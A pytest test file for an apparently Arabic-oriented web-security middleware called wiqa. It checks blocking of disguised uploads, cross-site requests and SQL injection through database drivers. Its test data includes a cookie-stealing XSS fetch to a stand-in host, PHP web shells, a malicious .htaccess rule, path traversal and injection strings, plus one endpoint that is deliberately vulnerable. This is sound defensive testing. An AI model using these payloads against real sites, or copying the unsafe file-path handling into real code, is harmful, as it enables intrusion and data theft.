"""0.9.0: uploaded files, cross-site requests, direct database drivers, events file and monthly report."""
from __future__ import annotations

import io
import json
import os

import pytest
from fastapi import FastAPI, Request, UploadFile
from httpx import ASGITransport, AsyncClient
from werkzeug.test import Client

from wiqa import WiqaBlocked, WiqaMiddleware, WiqaWSGIMiddleware, install_guards
from wiqa.context import RequestInputs, activate, deactivate
from wiqa.cross_site import check as cross_check
from wiqa.cross_site import normalize_origins
from wiqa.report import main as report_main
from wiqa.upload_guard import FormScan, Upload, check_upload

PEER = ("203.0.113.7", 5000)
JPEG = b"\xff\xd8\xff\xe0\x00\x10JFIF\x00" + bytes(range(256)) * 40 + b"\xff\xd9"
PNG = b"\x89PNG\r\n\x1a\n" + bytes(range(256)) * 20
PDF = b"%PDF-1.7\n1 0 obj << /Type /Catalog >> endobj\n%%EOF"
PLAIN_SVG = b'<svg xmlns="http://www.w3.org/2000/svg" width="10" height="10"><circle r="4"/></svg>'


def _client(app, peer=PEER) -> AsyncClient:
    return AsyncClient(transport=ASGITransport(app=app, client=peer), base_url="http://test")


def _upload(name: str, content: bytes, content_type: str = "") -> Upload:
    return Upload("file", name, content_type, content)


# ---------- uploads: what must pass ----------

@pytest.mark.parametrize("name,content,ctype", [
    ("photo.jpg", JPEG, "image/jpeg"),
    ("صورة.png", PNG, "image/png"),
    ("renamed.jpg", PNG, "image/jpeg"),  # a PNG named .jpg: wrong, but harmless
    ("invoice.pdf", PDF, "application/pdf"),
    ("logo.svg", PLAIN_SVG, "image/svg+xml"),
    ("notes.txt", "ملاحظات: الطلب رقم 5 <مهم>".encode(), "text/plain"),
    ("data.csv", b"name,price\nmilk,20\n", "text/csv"),
    ("report.docx", b"PK\x03\x04" + bytes(range(256)) * 30, "application/vnd.openxmlformats"),
    ("index.html", b"<html><body><h1>hello</h1></body></html>", "text/html"),
    ("tool.exe", b"MZ\x90\x00", "application/octet-stream"),  # a program named as one is not disguised
])
def test_ordinary_files_pass(name, content, ctype):
    assert check_upload(_upload(name, content, ctype)) is None


# ---------- uploads: what must be stopped ----------

@pytest.mark.parametrize("name,content,ctype,detail", [
    ("avatar.jpg", b"<html><script>fetch('//evil/'+document.cookie)</script></html>", "image/jpeg", "disguised"),
    ("avatar.png", b"<!DOCTYPE html><img src=x onerror=alert(1)>", "image/png", "disguised"),
    ("shell.php.jpg", JPEG[:20] + b"<?php system($_GET['c']); ?>" + JPEG[20:], "image/jpeg", "disguised"),
    ("cv.pdf", b"\x7fELF\x02\x01\x01", "application/pdf", "disguised"),
    ("logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)"/>', "image/svg+xml", "active-svg"),
    ("logo.svg", b"<svg><script>alert(1)</script></svg>", "", "active-svg"),
    ("page.html", b"<html><script>steal()</script></html>", "text/html", "active-html"),
    ("cmd.php", b"<?php echo shell_exec($_GET['x']); ?>", "application/x-php", "server-script"),
    (".htaccess", b"AddType application/x-httpd-php .jpg", "text/plain", "server-config"),
])
def test_dangerous_files_are_caught(name, content, ctype, detail):
    finding = check_upload(_upload(name, content, ctype))
    assert finding is not None and finding.kind == "malicious-upload" and finding.detail == detail


def test_multipart_parsing_reads_fields_and_arabic_names():
    boundary = "----wiqa"
    body = (f"--{boundary}\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nكشري\r\n"
            f"--{boundary}\r\nContent-Disposition: form-data; name=\"file\"; "
            f"filename*=utf-8''%D8%B5%D9%88%D8%B1%D8%A9.jpg\r\nContent-Type: image/jpeg\r\n\r\n").encode()
    body += JPEG + f"\r\n--{boundary}--\r\n".encode()
    form = FormScan.start(f"multipart/form-data; boundary={boundary}")
    form.feed(body, last=True)
    assert form.fields == [("title", "كشري"), ("file.filename", "صورة.jpg")]
    assert form.findings == []


def _upload_app(findings: list, **options) -> FastAPI:
    app = FastAPI()
    app.add_middleware(WiqaMiddleware, on_finding=lambda f, p: findings.append(f), **options)

    @app.post("/avatar")
    async def avatar(file: UploadFile) -> dict:
        return {"size": len(await file.read()), "name": file.filename}

    return app


@pytest.mark.asyncio
async def test_upload_endpoint_blocks_disguised_files_and_keeps_real_ones():
    findings: list = []
    async with _client(_upload_app(findings, mode="block")) as client:
        good = await client.post("/avatar", files={"file": ("me.jpg", JPEG, "image/jpeg")})
        bad = await client.post("/avatar", files={"file": ("me.jpg", b"<html><script>x()</script>", "image/jpeg")})
    assert good.status_code == 200 and good.json() == {"size": len(JPEG), "name": "me.jpg"}
    assert bad.status_code == 403 and bad.json()["kind"] == "malicious-upload"
    assert [f.detail for f in findings] == ["disguised"]


@pytest.mark.asyncio
async def test_uploads_above_the_limit_are_judged_as_the_app_reads_them():
    async with _client(_upload_app([], mode="block", max_upload=1_000)) as client:
        response = await client.post("/avatar", files={"file": ("big.jpg", b"<html><script>x()</script>" + JPEG,
                                                                "image/jpeg")})
        fine = await client.post("/avatar", files={"file": ("big.jpg", JPEG + b"x" * 5_000, "image/jpeg")})
    assert response.status_code == 403
    assert fine.status_code == 200 and fine.json()["size"] == len(JPEG) + 5_000


@pytest.mark.asyncio
async def test_upload_file_names_reach_the_path_guard(tmp_path):
    app = FastAPI()
    app.add_middleware(WiqaMiddleware, mode="block")
    folder = tmp_path / "uploads"
    folder.mkdir()

    @app.post("/save")
    async def save(file: UploadFile) -> dict:
        with open(os.path.join(str(folder), file.filename), "wb") as handle:  # vulnerable on purpose
            handle.write(await file.read())
        return {"ok": True}

    async with _client(app) as client:
        fine = await client.post("/save", files={"file": ("صورة.jpg", JPEG, "image/jpeg")})
        bad = await client.post("/save", files={"file": ("../../evil.jpg", JPEG, "image/jpeg")})
    assert fine.status_code == 200 and bad.status_code == 403


def test_flask_upload_is_checked_too():
    flask = pytest.importorskip("flask")
    app = flask.Flask(__name__)

    @app.post("/avatar")
    def avatar():
        return {"size": len(flask.request.files["file"].read())}

    client = Client(WiqaWSGIMiddleware(app, mode="block"))
    good = client.post("/avatar", data={"file": (io.BytesIO(JPEG), "me.jpg", "image/jpeg")})
    bad = client.post("/avatar", data={"file": (io.BytesIO(b"<svg onload=alert(1)>"), "me.svg", "image/svg+xml")})
    assert good.status_code == 200 and good.json == {"size": len(JPEG)}
    assert bad.status_code == 403


@pytest.mark.asyncio
async def test_multipart_text_fields_are_scanned_like_forms():
    app = FastAPI()
    app.add_middleware(WiqaMiddleware, mode="block")

    @app.post("/post")
    async def post(request: Request) -> dict:
        form = await request.form()
        return {"n": len(form)}

    async with _client(app) as client:
        fine = await client.post("/post", files={"file": ("a.jpg", JPEG, "image/jpeg")}, data={"text": "أهلا <3"})
        bad = await client.post("/post", files={"file": ("a.jpg", JPEG, "image/jpeg")},
                                data={"text": "<script>steal()</script>"})
    assert fine.status_code == 200 and bad.status_code == 403


# ---------- cross-site requests ----------

BROWSER = {"cookie": "session=abc", "host": "shop.example.com"}
NONE: frozenset = frozenset()


def test_cross_site_rules():
    # the browser says another site sent it, with this site's cookies: a forged request
    assert cross_check("POST", {**BROWSER, "sec-fetch-site": "cross-site"}, NONE).detail == "cross-site"
    assert cross_check("DELETE", {**BROWSER, "origin": "https://evil.net"}, NONE).detail == "foreign-origin"


@pytest.mark.parametrize("method,headers", [
    ("GET", {**BROWSER, "sec-fetch-site": "cross-site"}),  # reading is not changing
    ("POST", {**BROWSER, "sec-fetch-site": "same-origin"}),
    ("POST", {**BROWSER, "sec-fetch-site": "same-site"}),  # app.example.com -> api.example.com
    ("POST", {**BROWSER, "origin": "https://admin.example.com", "host": "api.example.com"}),
    ("POST", {"host": "shop.example.com", "content-type": "application/json"}),  # webhook / integration
    ("POST", {"host": "shop.example.com", "origin": "https://partner.io"}),  # server-to-server, no cookies
    ("POST", {**BROWSER, "sec-fetch-site": "cross-site", "authorization": "Bearer t"}),  # token auth
    ("POST", {**BROWSER, "origin": "null"}),  # sandboxed frames and redirects: nothing reliable
    ("POST", BROWSER),  # old browser, no headers at all
])
def test_cross_site_never_judges_integrations_or_same_site(method, headers):
    assert cross_check(method, headers, NONE) is None


def test_trusted_origins_pass():
    trusted = normalize_origins(["https://accept.paymob.com", "secure.fawry.com"])
    headers = {**BROWSER, "sec-fetch-site": "cross-site", "origin": "https://accept.paymob.com"}
    assert cross_check("POST", headers, trusted) is None


def _transfer_app(findings: list, **options) -> FastAPI:
    app = FastAPI()
    app.add_middleware(WiqaMiddleware, on_finding=lambda f, p: findings.append(f), **options)

    @app.post("/transfer")
    async def transfer() -> dict:
        return {"done": True}

    return app


@pytest.mark.asyncio
async def test_cross_site_is_logged_by_default_and_blocked_when_asked():
    forged = {"cookie": "session=abc", "sec-fetch-site": "cross-site", "origin": "https://evil.net"}
    findings: list = []
    async with _client(_transfer_app(findings, mode="block")) as client:
        assert (await client.post("/transfer", headers=forged)).status_code == 200
    assert [f.kind for f in findings] == ["cross-site-request"]
    async with _client(_transfer_app([], mode="block", cross_site="block")) as client:
        blocked = await client.post("/transfer", headers=forged)
        own = await client.post("/transfer", headers={"cookie": "session=abc", "sec-fetch-site": "same-origin"})
    assert blocked.status_code == 403 and blocked.json()["kind"] == "cross-site-request"
    assert own.status_code == 200


def test_cross_site_option_is_validated():
    with pytest.raises(ValueError):
        WiqaMiddleware(FastAPI(), cross_site="yes")


# ---------- direct database drivers ----------

class _Dummy:
    """Stands in for a connection or cursor: Wiqa must decide before the driver is ever used."""


def _in_request(*strings: str):
    inputs = RequestInputs(strings=list(strings), mode="block")
    return activate(inputs)


@pytest.mark.asyncio
async def test_asyncpg_f_string_injection_is_blocked_before_the_query():
    from asyncpg.connection import Connection

    install_guards()
    payload = "1 OR 1=1"
    token = _in_request(payload)
    try:
        with pytest.raises(WiqaBlocked):
            await Connection.fetch(_Dummy(), f"SELECT * FROM orders WHERE id = {payload}")
        with pytest.raises(Exception) as safe:  # parameterized: Wiqa lets it through to the (fake) driver
            await Connection.fetch(_Dummy(), "SELECT * FROM orders WHERE id = $1", payload)
        assert not isinstance(safe.value, WiqaBlocked)
    finally:
        deactivate(token)


def test_psycopg_and_pymysql_f_string_injection_is_blocked():
    import psycopg
    from pymysql.cursors import Cursor as MySQLCursor

    install_guards()
    name = "x' OR '1'='1"
    token = _in_request(name)
    try:
        with pytest.raises(WiqaBlocked):
            psycopg.Cursor.execute(_Dummy(), f"SELECT * FROM users WHERE name = '{name}'")
        with pytest.raises(WiqaBlocked):
            MySQLCursor.execute(_Dummy(), f"SELECT * FROM users WHERE name = '{name}'")
        with pytest.raises(Exception) as safe:
            psycopg.Cursor.execute(_Dummy(), "SELECT * FROM users WHERE name = %s", (name,))
        assert not isinstance(safe.value, WiqaBlocked)
    finally:
        deactivate(token)


def test_psycopg2_connections_get_a_checking_cursor():
    import psycopg2

    from wiqa import driver_guard
    import psycopg2.extensions

    install_guards()
    given = {}
    psycopg2._connect, original = (lambda dsn, connection_factory=None, **kw: given.update(f=connection_factory)), psycopg2._connect
    try:
        psycopg2.connect("dbname=x")
    finally:
        psycopg2._connect = original
    assert issubclass(given["f"], psycopg2.extensions.connection)
    assert given["f"].cursor is driver_guard._Psycopg2Connection.cursor


def test_drivers_do_nothing_outside_requests():
    import psycopg

    install_guards()
    with pytest.raises(Exception) as error:
        psycopg.Cursor.execute(_Dummy(), "SELECT 1 WHERE 'a' = '' OR 1=1")
    assert not isinstance(error.value, WiqaBlocked)


# ---------- events file and monthly report ----------

@pytest.mark.asyncio
async def test_events_file_feeds_an_arabic_monthly_report(tmp_path):
    events = tmp_path / "events.jsonl"
    app = FastAPI()
    app.add_middleware(WiqaMiddleware, mode="block", ban_after=2, events_file=str(events))

    @app.get("/search")
    async def search(q: str = "") -> dict:
        return {"q": q}

    async with _client(app) as client:
        assert (await client.get("/search", params={"q": "كشري"})).status_code == 200
        for _ in range(2):
            await client.get("/search", params={"q": "<script>alert(1)</script>"})
    lines = [json.loads(line) for line in events.read_text(encoding="utf-8").splitlines()]
    assert [e["action"] for e in lines] == ["blocked", "blocked", "banned"]
    assert all("alert" not in json.dumps(e) for e in lines)  # what the attacker typed is never stored

    month = lines[0]["time"][:7]
    output = tmp_path / "report.html"
    assert report_main([str(events), "--month", month, "--site", "متجر الريحان", "-o", str(output)]) == 0
    page = output.read_text(encoding="utf-8")
    assert "متجر الريحان" in page and "زرع كود في الصفحات" in page and "<b>2</b><span>محاولة هجوم" in page
    assert "<script" not in page
